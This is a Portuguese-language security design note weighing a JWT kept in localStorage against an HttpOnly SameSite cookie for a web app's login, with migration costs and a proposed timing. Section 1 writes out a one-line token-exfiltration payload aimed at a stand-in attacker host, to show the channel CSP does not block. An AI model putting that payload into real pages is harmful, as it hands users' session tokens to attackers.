# M20 — Avaliação: token em `localStorage` × cookie `HttpOnly`

> Escrito em **2026-08-15**, como parte da trilha M14–M20 do
> [PLANO-DE-PRODUCAO.md](PLANO-DE-PRODUCAO.md). **Este documento decide, não
> implementa** — o critério de aceite do M20 é exatamente "nenhuma linha de
> código muda nesta avaliação". A implementação só acontece com decisão do
> responsável, e o momento recomendado está na §5.

## 1. O que existe hoje, conferido no código

- O login devolve um **JWT HS256** (`app/core/security.py`): validade de
  **60 min** (`ACCESS_TOKEN_EXPIRE_MINUTES`), teto absoluto de sessão de
  **12 h** (`sli` no payload, `SESSAO_MAXIMA_HORAS`).
- A tela guarda o token em **`localStorage`** (`scorm_token`, `app.js`) e o
  envia no header `Authorization: Bearer ...` em toda chamada.
- A **renovação** é por iniciativa do cliente: `renovarSePreciso()` lê o `exp`
  do próprio token (sem validar assinatura — só para decidir *quando*) e chama
  `POST /api/v1/auth/renovar`, que relê o usuário do banco (conta desativada
  para de renovar na hora) e respeita o teto de 12 h.
- O **logout é só do lado do cliente**: apagar o `localStorage`. Não existe
  invalidação no servidor — um token roubado vale até expirar.
- O próprio `app.js` documenta desde a criação: *"Em producao o padrao mais
  seguro e cookie httpOnly + SameSite"*. Este documento é a avaliação que essa
  nota pedia.

**O que já mitiga o risco hoje** (e por que isto não é urgência): o A.1 (XSS
armazenado) foi corrigido em 2026-08-02 e travado por lint que se autotesta
(`verificar_html_seguro.py`); a CSP é `script-src 'self'` desde o SEG-7, com
`connect-src 'self'` — um payload residual não carrega script externo nem
exfiltra o token por `fetch`/XHR. O canal que **sobra** é navegação de topo
(`location='https://atacante?t='+token`), que CSP não bloqueia. E o token
expira em 60 min, com teto de 12 h.

## 2. Os dois desenhos

### A — como está: JWT em `localStorage` + header `Authorization`

| | |
|---|---|
| **Contra XSS** | o token é **legível por JavaScript**. Qualquer XSS que escape do lint + CSP lê e exfiltra (por navegação, já que `connect-src` fecha o fetch). Roubou = sessão inteira até o `exp`. |
| **Contra CSRF** | imune por construção: outro site não consegue fazer o navegador anexar o header `Authorization`. |
| **Custo de manter** | zero. |

### B — cookie `HttpOnly` + `Secure` + `SameSite`

| | |
|---|---|
| **Contra XSS** | o token deixa de ser legível por JS. Um XSS residual ainda **age em nome do usuário enquanto a aba está aberta** (chama a API pelo cookie) — o que ele perde é levar o token embora para usar depois, de outra máquina. É redução real de dano, não imunidade. |
| **Contra CSRF** | o navegador passa a anexar o cookie sozinho, então **nasce a necessidade de defesa própria**: `SameSite=Lax` cobre o grosso; a defesa completa é exigir um header custom (`X-Requested-With` ou token CSRF) nas rotas de escrita — header custom não sai em requisição cross-site simples. |
| **Custo de migrar** | ver §4. Não é troca de lugar: é mexer **no portão de entrada**, o módulo mais testado do sistema. |

## 3. O que muda em renovação, expiração e logout

| Fluxo | Hoje (localStorage) | Com cookie `HttpOnly` |
|---|---|---|
| **Renovação** | o cliente lê o `exp` do token e decide chamar `/renovar` | o cliente **não consegue mais ler o token**. Ou o servidor renova sozinho (re-emite o cookie perto do vencimento, a cada resposta), ou o `/renovar` passa a ser chamado por relógio/na falha 401. A leitura local do `exp` morre. |
| **Expiração** | 401 → a tela volta ao login | igual — mas o 401 precisa continuar distinguível de "sem permissão" (403), como o `testar_auth` já exige |
| **Logout** | apagar o `localStorage` | exige **endpoint** (`POST /auth/sair`) que sobrescreva o cookie com `Max-Age=0` — JS não apaga cookie `HttpOnly`. É também a chance de criar invalidação de sessão no servidor, que hoje não existe em nenhum dos dois desenhos. |
| **Duas abas** | compartilham o token via `localStorage` | compartilham o cookie — sem mudança percebida |
| **API por script/cURL** | `Authorization: Bearer` funciona | manter o header como **segundo caminho** aceito, ou toda automação quebra |

## 4. Custo da migração B, por camada

1. **Backend** (`security.py`, `dependencies.py`, `auth.py`): emitir cookie no
   login (`HttpOnly; Secure; SameSite=Lax; Path=/`), dependência de
   autenticação lendo cookie **e** header (transição), endpoint de logout,
   defesa CSRF nas rotas de escrita. ~1 dia.
2. **Tela** (`app.js`): remover `CHAVE_TOKEN`/`pegarToken`/`salvarToken`, o
   header `Authorization` das ~dezenas de chamadas, e a lógica de
   `renovarSePreciso` baseada em ler o `exp`. ~1 dia, mexendo no arquivo de
   3.185 linhas que a Etapa 13 quer decompor — **melhor depois da
   decomposição, não antes**.
3. **Testes**: `testar_auth` (97 verificações sobre o portão de entrada) e as
   partes de sessão do `testar_rotas`/`testar_e2e` precisam de revisão — o
   custo dominante, e o motivo de não fazer isso "de carona" em outra rodada.
4. **Cabeçalhos**: nada muda na CSP; `Set-Cookie` convive com o middleware
   ASGI atual.

Total honesto: **2–4 dias** com a suíte re-verde, mais o risco inerente de
mexer em autenticação — que é o módulo onde erro vira incidente, não bug.

## 5. Decisão proposta

**Migrar para cookie `HttpOnly` + `SameSite=Lax` + `Secure`, no marco do M6
(HTTPS) — e não antes, nem depois.**

- **Não antes**, por três motivos: `Secure` sem HTTPS não faz sentido (a
  dependência que o próprio plano registra); hoje o sistema é local e
  single-user, onde o ganho é teórico; e o custo dominante (re-testar o portão
  de entrada) seria pago duas vezes se o M6 mudar qualquer coisa de sessão.
- **Não depois**: o M6 é o momento em que a URL deixa de ser `127.0.0.1` e o
  tráfego passa a atravessar rede corporativa — é quando o modelo de ameaça
  muda de verdade. Subir HTTPS e continuar com token legível por JS seria
  endurecer a metade barata e adiar a metade que importa.
- **Enquanto isso**: manter `localStorage` é aceitável **pelas mitigações já
  medidas** (lint A.1 + CSP `script-src 'self'`/`connect-src 'self'` + token de
  60 min/12 h), e qualquer mudança na tela que enfraqueça uma delas reabre esta
  avaliação.

**Plano de migração, se aprovada** (na ordem, cada passo com a suíte verde):

1. backend emite cookie **e** continua aceitando `Authorization` (transição);
2. tela para de guardar token; renovação vira re-emissão pelo servidor;
3. endpoint de logout + defesa CSRF (header custom nas rotas de escrita);
4. `testar_auth` reescrito para o desenho novo — inclusive os casos de CSRF;
5. remover a aceitação do `Authorization` na tela (mantê-la para API/scripts é
   decisão do responsável — automação usa header, navegador usa cookie).

## 6. O que este documento NÃO decide

- **Invalidação de sessão no servidor** (logout que mata token roubado):
  melhora os dois desenhos, não é exclusiva do cookie. Fica como item próprio
  se o responsável quiser.
- **SSO corporativo**: se a resposta à pergunta 1 da §6 do plano de produção
  ("fica na rede da Revvo ou exposto?") for "exposto", SSO sobe de prioridade
  e esta migração deve ser reavaliada dentro dele, não antes dele.
